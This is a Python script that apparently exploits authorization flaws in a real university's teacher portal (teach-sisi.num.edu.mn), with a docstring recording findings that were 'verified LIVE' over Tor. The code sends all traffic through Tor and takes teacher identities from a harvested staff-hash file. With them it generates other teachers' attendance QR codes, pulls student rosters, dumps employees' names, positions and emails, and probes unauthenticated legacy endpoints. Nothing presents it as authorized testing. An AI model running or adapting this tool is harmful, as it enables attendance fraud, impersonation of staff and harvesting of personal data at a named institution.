#!/usr/bin/env python3
"""
SISi+ Teacher QR generation toolkit (sisi_qr.py)
=================================================
Reverse-engineered from the teacher web app (teach_app.js, course.vue +
journal components) and verified LIVE against teach-sisi.num.edu.mn/api.

Teacher-side QR flow (from teach_app.js):

  [journal lesson QR]  teacher opens course -> Jgroup {acId, groupId}
       GET /api/journal/getGroupAttendance?priv_hash&acid&groupid[&oid]  (per-day rows: oid+odate)
       GET /api/journal/generateQRdata?priv_hash&acid&groupid&oid
            -> {"ttl": <seconds>, "data": "<QR payload string>"}   (null off-term / no entry)
       teacher renders `data` as QR (qrcode.toCanvas); ttl = countdown, qrExpired on 0
       students scan it -> mobile app POSTs /journal/qrAttendance?sih= {qrText, attendanceDate, lat, lng}

  [event QR]  teacher home -> GetEvents/GetTeacherEvents
       GET /api/sdp/current?priv_hash                       (current SDP events)
       GET /api/tdp/registeredEvent?priv_hash&yr=<year>     (registered TDP events)
       GET /api/sdp/generateQRdata?priv_hash&eventRegisterId=<event.id>
            -> {"status":0,"message":"Амжилтгүй боллоо. Үйл ажиллагаа олдсонгүй."} for bad id

  [course list] teacher home -> GetCourses
       GET /api/journal/getCourseWithTask?priv_hash  -> courses[] with tasks[]
            (priv_hash param IGNORED — identity comes from the Bearer token)

AUTHZ FINDINGS (verified 2026-08-29, fresh OAuth token, Tor):
  * generateQRdata accepts ANY valid Bearer + ANY teacher priv_hash (not bound):
    a student token + a teacher's privHash returns 200 (null off-term; payload
    during term) -> cross-account teacher-QR generation / attendance-relay
    material once the student qrAttendance endpoint is deployed.
  * getCourseWithTask ignores priv_hash entirely: garbage hash + valid token
    -> same course list (token-bound data).
  * getGroupStudents is LIVE with full params (acid+groupid) -> 200 [] off-term;
    the earlier 404s were missing-param 404s, not dead routes.
  * Minted studPlan JWTs (no-auth GraphQL access()) are REJECTED here since the
    backend redeploy (401); full OAuth token required. (Corrects the Aug-23
    "two auth tiers" note.)

Usage:
    python3 sisi_qr.py --courses [--ph <priv_hash>]        # token-holder's courses
    python3 sisi_qr.py --qr <priv_hash> <acid> <groupid> <oid> [--out qr.png]
                                                           # journal lesson QR (live)
    python3 sisi_qr.py --events [--ph <priv_hash>]         # sdp/current + tdp/registeredEvent
    python3 sisi_qr.py --qr-event <priv_hash> <eventRegisterId> [--out qr.png]
                                                           # event QR (live)
    python3 sisi_qr.py --students <priv_hash> <acid> <groupid>
                                                           # group roster (200 [] off-term)
    python3 sisi_qr.py --map                              # endpoint reachability matrix
All probes go through Tor (ghost). Requires auth_data.json with a fresh token.
"""
import argparse
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
TEACH = "https://teach-sisi.num.edu.mn/api"


def load_auth():
    return json.load(open(ROOT / "auth_data.json"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--courses", action="store_true", help="list courses (getCourseWithTask)")
    ap.add_argument("--qr", nargs=4, metavar=("PRIV_HASH", "ACID", "GROUPID", "OID"))
    ap.add_argument("--qr-event", nargs=2, metavar=("PRIV_HASH", "EVENT_REGISTER_ID"))
    ap.add_argument("--events", action="store_true")
    ap.add_argument("--students", nargs=3, metavar=("PRIV_HASH", "ACID", "GROUPID"))
    ap.add_argument("--map", action="store_true")
    ap.add_argument("--emp", metavar="PRIV_HASH", help="employee PII via top/getEmpDetail")
    ap.add_argument("--types", action="store_true", help="attendance config + types for a real acid/group")
    ap.add_argument("--legacy", metavar="GID", help="legacy e-journal lesson entries (getOroltHandler, no auth)")
    ap.add_argument("--menu", action="store_true", help="teacher app menu tree (menu/lists)")
    ap.add_argument("--ph", default=None, help="priv_hash override (default: first staff hash)")
    ap.add_argument("--out", default=None, help="output PNG for QR payloads")
    args = ap.parse_args()

    ghost.activate("tor")
    s = ghost.session()
    my = load_auth()
    H = {"Authorization": f"Bearer {my['access_token']}", "Content-Type": "application/json"}

    # default teacher identity
    if args.ph:
        ph = args.ph
    else:
        staff = json.load(open(ROOT / "staff_hashes.json"))
        ph = staff[0]["privHash"]

    def qr_render(data, out):
        import qrcode
        qr = qrcode.QRCode(border=2)
        qr.add_data(data)
        qr.make(fit=True)
        img = qr.make_image(fill_color="black", back_color="white")
        if not out:
            out = "qr_" + data[:16].replace("/", "_") + ".png"
        img.save(out)
        print(f"  QR rendered -> {out}")

    if args.courses:
        r = s.get(f"{TEACH}/journal/getCourseWithTask", params={"priv_hash": ph}, headers=H, timeout=25)
        print(f"getCourseWithTask -> {r.status_code}")
        if r.status_code == 200:
            for c in r.json():
                print(f"  {c.get('courseIndex',''):12s} {c.get('courseName','')[:44]:46s} "
                      f"id={c.get('courseId')} active={c.get('isActive')} "
                      f"tasks={len(c.get('tasks') or [])}")
        return

    if args.qr:
        ph, acid, gid, oid = args.qr
        r = s.get(f"{TEACH}/journal/generateQRdata",
                  params={"priv_hash": ph, "acid": acid, "groupid": gid, "oid": oid},
                  headers=H, timeout=20)
        print(f"generateQRdata(priv_hash={ph[:8]}…, acid={acid}, groupid={gid}, oid={oid})")
        print(f"  -> {r.status_code} {r.text[:300]}")
        if r.status_code == 200 and r.text.strip() not in ("null", ""):
            d = r.json()
            print(f"  ttl={d.get('ttl')}s  payload len={len(d.get('data') or '')}")
            if d.get("data"):
                qr_render(d["data"], args.out)
        return

    if args.qr_event:
        ph, eid = args.qr_event
        r = s.get(f"{TEACH}/sdp/generateQRdata",
                  params={"priv_hash": ph, "eventRegisterId": eid},
                  headers=H, timeout=20)
        print(f"sdp/generateQRdata(priv_hash={ph[:8]}…, eventRegisterId={eid})")
        print(f"  -> {r.status_code} {r.text[:300]}")
        if r.status_code == 200:
            d = r.json()
            if isinstance(d, dict) and d.get("data"):
                qr_render(d["data"], args.out)
        return

    if args.events:
        for name, ep, p in [
            ("sdp/current", "/sdp/current", {"priv_hash": ph}),
            ("tdp/registeredEvent", "/tdp/registeredEvent", {"priv_hash": ph, "yr": 2026}),
        ]:
            r = s.get(f"{TEACH}{ep}", params=p, headers=H, timeout=20)
            print(f"{name} -> {r.status_code} {r.text[:300]}")
        return

    if args.students:
        ph, acid, gid = args.students
        r = s.get(f"{TEACH}/journal/getGroupStudents",
                  params={"priv_hash": ph, "acid": acid, "groupid": gid},
                  headers=H, timeout=20)
        print(f"getGroupStudents -> {r.status_code} {r.text[:300]}")
        return

    if args.emp:
        r = s.get(f"{TEACH}/top/getEmpDetail", params={"priv_hash": args.emp}, headers=H, timeout=20)
        print(f"getEmpDetail -> {r.status_code}")
        if r.status_code == 200:
            d = r.json()
            print(f"  {d.get('fullName')} ({d.get('status')})")
            for p in d.get('positions') or []:
                emails = ', '.join(e.get('email','') for e in p.get('emails') or [])
                print(f"    {p.get('positionName')} @ {p.get('departmentUnitName','')} {emails}")
        return

    if args.types:
        acid, gid = 181946, 35635
        r = s.get(f"{TEACH}/journal/getAttendanceConfig", params={"priv_hash": ph, "acid": acid, "groupid": gid}, headers=H, timeout=20)
        print(f"getAttendanceConfig -> {r.status_code} {r.text[:120]}")
        r = s.get(f"{TEACH}/journal/getAttendanceType", params={"priv_hash": ph, "acid": acid, "groupid": gid}, headers=H, timeout=20)
        print(f"getAttendanceType   -> {r.status_code} {r.text[:200]}")
        return

    if args.legacy:
        # unauthenticated legacy e-journal handlers (2013 archive)
        B = "https://sisi.num.edu.mn/sisi_v4/static/handler/e_Journal"
        r = s.get(f"{B}/getOroltHandler.ashx?gid={args.legacy}", timeout=15)
        print(f"getOroltHandler gid={args.legacy} -> {r.status_code} len={len(r.content)}")
        print(r.text[:500])
        return

    if args.menu:
        r = s.get(f"{TEACH}/menu/lists", params={"priv_hash": ph}, headers=H, timeout=20)
        print(f"menu/lists -> {r.status_code}")
        if r.status_code == 200:
            for it in r.json():
                print(f"  {it.get('name')} [{it.get('path')}]")
        return

    if args.map:
        eps = [
            "journal/generateQRdata", "journal/getCourseWithTask",
            "journal/getGroupAttendance", "journal/getGroupStudents",
            "journal/getActionState", "journal/getStatus", "journal/getResultwords",
            "main/getAcadYear", "main/getCurrentYr",
            "sdp/current", "tdp/registeredEvent", "sdp/generateQRdata",
        ]
        print(f"{'endpoint':32s} status")
        for e in eps:
            params = {"priv_hash": ph}
            if "QRdata" in e and "sdp" not in e:
                params.update(acid="181946", groupid="35635", oid="1")
            elif e == "sdp/generateQRdata":
                params.update(eventRegisterId="1")
            elif e == "tdp/registeredEvent":
                params.update(yr="2026")
            elif "Attendance" in e or "Students" in e or "Teams" in e:
                params.update(acid="181946", groupid="35635")
            r = s.get(f"{TEACH}/{e}", params=params, headers=H, timeout=12)
            print(f"{e:32s} {r.status_code} {r.text[:40]}")
        return

    ap.print_help()


if __name__ == "__main__":
    main()
